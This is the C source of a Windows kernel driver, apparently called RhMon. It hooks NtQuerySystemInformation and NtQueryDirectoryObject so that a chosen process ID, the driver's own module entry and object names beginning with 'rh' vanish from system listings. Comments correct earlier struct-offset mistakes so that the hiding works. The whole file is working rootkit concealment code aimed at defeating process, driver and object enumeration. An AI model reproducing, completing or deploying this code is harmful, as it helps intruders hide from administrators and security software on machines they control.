#include "Hooks.h"
#include <stddef.h> /* offsetof for the layout asserts below */

/* SYSTEM_PROCESS_INFORMATION: UniqueProcessId is at offset 80
   (0x50): NextEntryOffset(0), NumberOfThreads(4), Reserved1[48](8..56),
   ImageName UNICODE_STRING(56..72), BasePriority(72), padding(76).
   The sketch's layout put it at 56, which reads KernelTime, never a PID. */
typedef struct _RH_PROC_INFO {
    ULONG NextEntryOffset;
    ULONG NumberOfThreads;
    UCHAR Reserved1[48];
    UCHAR ImageName[16]; /* UNICODE_STRING */
    ULONG BasePriority;
    ULONG Reserved2;
    HANDLE UniqueProcessId;
} RH_PROC_INFO;

/* SYSTEM_MODULE_INFORMATION entry (see ntddk.h SYSTEM_MODULE):
   ImageName is at offset 28 and ModuleNameOffset is the offset of the
   bare module name inside ImageName. The sketch's layout was shifted by 4. */
typedef struct _RH_MODULE_INFO {
    PVOID  ImageBase;
    ULONG  ImageSize;
    ULONG  Flags;
    USHORT ModuleNameLength;
    USHORT ModuleNameOffset;
    ULONG  Reserved[2];
    CHAR   ImageName[256];
} RH_MODULE_INFO;

typedef struct _RH_MODULES {
    ULONG NumberOfModules;
    RH_MODULE_INFO Modules[1];
} RH_MODULES;

typedef struct _RH_OBJ_DIR_INFO {
    UNICODE_STRING Name;
    UNICODE_STRING TypeName;
} RH_OBJ_DIR_INFO;

typedef char RH_ASSERT_PID_OFF[(offsetof(RH_PROC_INFO, UniqueProcessId) == 80) ? 1 : -1];
typedef char RH_ASSERT_MOD_OFF[(offsetof(RH_MODULE_INFO, ModuleNameOffset) == 18) ? 1 : -1];

typedef NTSTATUS(NTAPI* PFN_QSI)(ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS(NTAPI* PFN_QDO)(HANDLE, PVOID, ULONG, BOOLEAN, BOOLEAN, PULONG, PULONG);

static PFN_QSI g_OrigQsi;
static PFN_QDO g_OrigQdo;

#define SYS_PROCESS_INFO   5
#define SYS_MODULE_INFO    11
#define SYS_SESSION_INFO   53
#define SYS_EXT_PROCESS    57
#define SYS_FULL_PROCESS   148

static CHAR LowerA(CHAR c) { return (c >= 'A' && c <= 'Z') ? (CHAR)(c + ('a' - 'A')) : c; }

/* Bounded case-insensitive equality against a NUL-terminated needle, without CRT. */
static BOOLEAN StrEqI(const CHAR* s, ULONG avail, const CHAR* needle)
{
    ULONG n = 0;
    ULONG i;
    if (!s || !needle) return FALSE;
    while (needle[n]) n++;
    if (n > avail) return FALSE;
    for (i = 0; i < n; i++) {
        if (LowerA(s[i]) != LowerA(needle[i])) return FALSE;
    }
    if (n < avail && s[n] != '\0') return FALSE;
    return TRUE;
}

static BOOLEAN WideStartsRh(const WCHAR* s, USHORT lenBytes)
{
    WCHAR a, b;
    if (!s || lenBytes < 4) return FALSE;
    a = s[0]; b = s[1];
    if (a >= L'A' && a <= L'Z') a = (WCHAR)(a + (L'a' - L'A'));
    if (b >= L'A' && b <= L'Z') b = (WCHAR)(b + (L'a' - L'A'));
    return a == L'r' && b == L'h';
}

static VOID HidePidFromBuffer(PVOID buf, PULONG retlen)
{
    RH_PROC_INFO* cur;
    RH_PROC_INFO* prev = NULL;
    ULONG remaining;

    if (!buf || !retlen || !g_State.HidePid) return;
    cur = (RH_PROC_INFO*)buf;
    remaining = *retlen;

    while (remaining >= sizeof(RH_PROC_INFO)) {
        ULONG next = cur->NextEntryOffset;
        if ((ULONG)(ULONG_PTR)cur->UniqueProcessId == (ULONG)g_State.HidePid) {
            if (prev) {
                if (next == 0) {
                    /* Hidden entry is last: new length is its offset, not `remaining`. */
                    prev->NextEntryOffset = 0;
                    *retlen -= remaining;
                } else {
                    prev->NextEntryOffset += next;
                    *retlen -= next;
                }
            } else {
                if (next == 0) { *retlen = 0; return; }
                if (next >= remaining) { *retlen = 0; return; }
                RtlMoveMemory(cur, (UCHAR*)cur + next, remaining - next);
                *retlen = remaining - next;
                continue;
            }
            return;
        }
        if (next == 0) return;
        if (next > remaining) return;
        prev = cur;
        cur = (RH_PROC_INFO*)((UCHAR*)cur + next);
        remaining -= next;
    }
}

static VOID HideDriverModule(PVOID buf)
{
    RH_MODULES* mods = (RH_MODULES*)buf;
    ULONG i;
    if (!mods || mods->NumberOfModules == 0) return;
    for (i = 0; i < mods->NumberOfModules; i++) {
        RH_MODULE_INFO* m = &mods->Modules[i];
        ULONG off = m->ModuleNameOffset;
        if (off < sizeof(m->ImageName) &&
            StrEqI(m->ImageName + off, (ULONG)sizeof(m->ImageName) - off, "rhmon.sys")) {
            ULONG tail = mods->NumberOfModules - i - 1;
            if (tail) RtlMoveMemory(&mods->Modules[i], &mods->Modules[i + 1], tail * sizeof(RH_MODULE_INFO));
            mods->NumberOfModules--;
            return;
        }
    }
}

static NTSTATUS NTAPI HookQsi(ULONG cls, PVOID buf, ULONG len, PULONG retlen)
{
    NTSTATUS s = g_OrigQsi(cls, buf, len, retlen);
    if (!NT_SUCCESS(s)) return s;

    switch (cls) {
    case SYS_PROCESS_INFO:
    case SYS_EXT_PROCESS:
    case SYS_FULL_PROCESS:
        HidePidFromBuffer(buf, retlen);
        break;
    case SYS_SESSION_INFO:
        if (buf && retlen && *retlen >= 24) {
            PVOID inner = *(PVOID*)((UCHAR*)buf + 8);
            ULONG innerLen = *(ULONG*)((UCHAR*)buf + 16);
            ULONG adjusted = innerLen;
            HidePidFromBuffer(inner, &adjusted);
            *(ULONG*)((UCHAR*)buf + 16) = adjusted;
        }
        break;
    case SYS_MODULE_INFO:
        if (g_State.HideDriverModule) HideDriverModule(buf);
        break;
    default:
        break;
    }
    return s;
}

static NTSTATUS NTAPI HookQdo(HANDLE dir, PVOID buf, ULONG len, BOOLEAN single,
                              BOOLEAN restart, PULONG ctx, PULONG retlen)
{
    if (!single) return g_OrigQdo(dir, buf, len, single, restart, ctx, retlen);

    for (ULONG guard = 0; guard < 4096; guard++) {
        NTSTATUS s = g_OrigQdo(dir, buf, len, single, restart, ctx, retlen);
        if (!NT_SUCCESS(s)) return s;
        RH_OBJ_DIR_INFO* e = (RH_OBJ_DIR_INFO*)buf;
        if (!e->Name.Buffer || e->Name.Length < 4) return s;
        if (!WideStartsRh(e->Name.Buffer, e->Name.Length)) return s;
        /* Entry names starting with "rh" (the RhMon device/symlink, rh*
           named objects) are skipped: consume the next entry instead. */
        continue;
    }
    return STATUS_SUCCESS;
}

static PVOID KernelExport(PCWSTR fn)
{
    UNICODE_STRING n;
    RtlInitUnicodeString(&n, fn);
    return MmGetSystemRoutineAddress(&n);
}

NTSTATUS RhInstallHooks(void)
{
    PVOID qsi = KernelExport(L"NtQuerySystemInformation");
    PVOID qdo = KernelExport(L"NtQueryDirectoryObject");
    if (!qsi || !qdo) return STATUS_PROCEDURE_NOT_FOUND;

    NTSTATUS s = RhHookAttach(qsi, (PVOID)(ULONG_PTR)HookQsi, &g_State.TrampQuerySystem, &g_State.LenQuerySystem);
    if (!NT_SUCCESS(s)) return s;
    s = RhHookAttach(qdo, (PVOID)(ULONG_PTR)HookQdo, &g_State.TrampQueryDir, &g_State.LenQueryDir);
    if (!NT_SUCCESS(s)) {
        RhHookDetach(qsi, g_State.TrampQuerySystem, g_State.LenQuerySystem);
        g_State.TrampQuerySystem = NULL;
        g_State.LenQuerySystem = 0;
        return s;
    }

    g_OrigQsi = (PFN_QSI)g_State.TrampQuerySystem;
    g_OrigQdo = (PFN_QDO)g_State.TrampQueryDir;
    InterlockedExchange(&g_State.HooksInstalled, 1);
    return STATUS_SUCCESS;
}

VOID RhRemoveHooks(void)
{
    if (!g_State.HooksInstalled) return;
    RhHookDetach(KernelExport(L"NtQuerySystemInformation"), g_State.TrampQuerySystem, g_State.LenQuerySystem);
    RhHookDetach(KernelExport(L"NtQueryDirectoryObject"), g_State.TrampQueryDir, g_State.LenQueryDir);
    g_State.TrampQuerySystem = NULL;
    g_State.TrampQueryDir = NULL;
    g_State.LenQuerySystem = 0;
    g_State.LenQueryDir = 0;
    InterlockedExchange(&g_State.HooksInstalled, 0);
}
